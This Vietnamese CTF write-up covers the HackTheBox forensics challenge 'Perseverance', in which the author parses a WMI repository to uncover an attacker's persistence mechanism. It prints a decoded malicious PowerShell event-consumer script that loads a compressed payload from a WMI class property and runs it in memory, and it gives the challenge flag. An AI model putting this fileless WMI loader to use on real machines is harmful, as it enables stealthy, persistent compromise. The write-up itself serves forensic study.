---
title: "Perseverance"
description: "During a recent security assessment of a well-known consulting company, the competent team found some employees' credentials in publicly available breach..."
pubDate: 2026-04-04
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** 1 file BTR tên `INDEX.BTR`, 3 file MAP `MAPPING1.MAP`, `MAPPING2.MAP`, `MAPPING3.MAP` và 1 file DATA `OBJECTS.DATA`.
* **Description:** Trong một đợt đánh giá bảo mật gần đây của một công ty tư vấn nổi tiếng, đội chuyên trách phát hiện thông tin đăng nhập của một số nhân viên trong các cơ sở dữ liệu bị lộ công khai. Họ đã nhờ chúng tôi truy vết hành động của những user này. Quá trình điều tra cho thấy một người trong số họ đã bị xâm nhập. Dù các kỹ sư bảo mật đã thực hiện các bước xử lý và tăng cường bảo vệ cho user cũng như hạ tầng nội bộ, tài khoản đó vẫn liên tục bị xâm nhập lại. Thu hẹp phạm vi điều tra để tìm cơ chế persistence, chúng tôi khá chắc kẻ tấn công đã dùng WMI để duy trì quyền truy cập. Bạn được cung cấp WMI repository từ máy trạm của user đó. Hãy phân tích và làm rõ kỹ thuật của chúng.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### WMI REPOSITORY PARSERRRR
Dựa vào thông tin từ đề bài, ta biết các file này thuộc về một `WMI repository`. Sau khi tìm hiểu, mình có thêm thông tin từ link này: [WMI repository file format](https://github.com/libyal/dtformats/blob/main/documentation/WMI%20repository%20file%20format.asciidoc)

* **WMI repository - Windows Management Instrumentation:** là cơ sở dữ liệu trung tâm lưu trữ dữ liệu quản trị của Windows.
* **INDEX.BTR:** File chỉ mục B-tree. Đóng vai trò làm index cho WMI repository, lưu cấu trúc B-tree giúp hệ thống tra cứu nhanh các object và class.
* **MAPPING#.MAP:** Các file ánh xạ (thường có 3 file: MAPPING1, MAPPING2, MAPPING3). Chúng quản lý trạng thái giao dịch của repository và duy trì ánh xạ giữa trang logic với trang vật lý trong file `OBJECTS.DATA`.
* **OBJECTS.DATA:** File dữ liệu chính chứa các đối tượng CIM (Common Information Model) thực tế, bao gồm định nghĩa class, instance và các payload WMI (nơi các cơ chế WMI persistence độc hại như Event Filters và Consumers thường được giấu).

Vì đề bài có nhắc đến `persistence`, ta có thể `strings` ba class chính trong `OBJECTS.DATA` là:
1. `__EventFilter`: điều kiện kích hoạt
2. `EventConsumer`: hành động sẽ chạy khi điều kiện kích hoạt thỏa mãn
3. `__FilterToConsumerBinding`: liên kết hai class trên lại với nhau

Ta nên xem `EventConsumer` trước vì nó chứa PowerShell hoặc lệnh mà attacker muốn chạy:

```bash
strings OBJECTS.DATA | grep "EventConsumer" -C 10
```

![](/images/posts/perseverance/2026-04-04_18-45.png)

Đó là một script PowerShell chứa payload mã hóa base64. Ta dùng CyberChef để decode script:

![](/images/posts/perseverance/2026-03-27_20-39.png)

```ps1
$file = ([WmiClass]'ROOT\cimv2:Win32_MemoryArrayDevice').Properties['Property'].Value;
sv o (New - Object IO.MemoryStream);
sv d (New - Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String($file), [IO.Compression.CompressionMode]::Decompress));
sv b (New - Object Byte[](1024));
sv r (gv d).Value.Read((gv b).Value, 0, 1024);
while ((gv r).Value  - gt 0)  {
    (gv o).Value.Write((gv b).Value, 0, (gv r).Value);
    sv r (gv d).Value.Read((gv b).Value, 0, 1024);
}
[Reflection.Assembly]::Load((gv o).Value.ToArray()).EntryPoint.Invoke(0, @(, [string[]]@()))|Out - Null
```

Script này sẽ lấy `Value` từ một class tên là `ROOT\cimv2:Win32_MemoryArrayDevice`, sau đó decode chuỗi base64 rồi giải nén payload. Nó đọc payload theo từng chunk 1024 byte, load thẳng vào RAM và thực thi mà không lưu xuống ổ đĩa (Fileless malware).

Ta cần tìm payload ẩn trong `Win32_MemoryArrayDevice`:

```bash
strings OBJECTS.DATA | grep "Win32_MemoryArrayDevice" -C 10
```

![](/images/posts/perseverance/2026-04-04_18-52.png)

Giờ áp dụng đúng logic của script để decode payload, ta dùng `CyberChef` với recipe `From Base64` và `Raw Inflate`. Tuy nhiên nhớ chuyển output sang `UTF-16 LE` thay vì dùng recipe `Remove null bytes`, vì payload thô trích ra có chứa các byte nhị phân ẩn, trong bài này là `00 31`:

* Nếu xóa null bytes, `00 31` sẽ biến thành `31`, tương ứng với ký tự ASCII `1`. Vì `1` là một ký tự base64 hợp lệ, recipe `From Base64` sẽ nhận nó, làm lệch quá trình decode và làm hỏng hoàn toàn flag.

* Ngược lại, `UTF-16 LE` hiểu `00 31` là một ký tự Unicode. Vì nó không phải ký tự base64 hợp lệ nên recipe base64 sẽ bỏ qua, giúp giữ nguyên vẹn payload gốc:
  
![](/images/posts/perseverance/2026-04-04_19-11.png)
<p align="center"><i>Dùng recipe Remove null bytes</i></p>

![](/images/posts/perseverance/2026-03-27_21-00.png)
<p align="center"><i>Decode output dưới dạng UTF-16 LE</i></p>

Thường mình hay dùng recipe `remove null bytes`, nhưng qua bài này mình mới thấy một thay đổi nhỏ như vậy cũng có thể dẫn đến hậu quả lớn. Quay lại payload đã decode, mình thấy một chuỗi base64 dạng `HTB`. Decode nó ra là dễ dàng lấy được flag.

### 3. Solution
1. **Kết quả:** Flag là `HTB{1_th0ught_WM1_w4s_just_4_M4N4g3m3nt_T00l}`
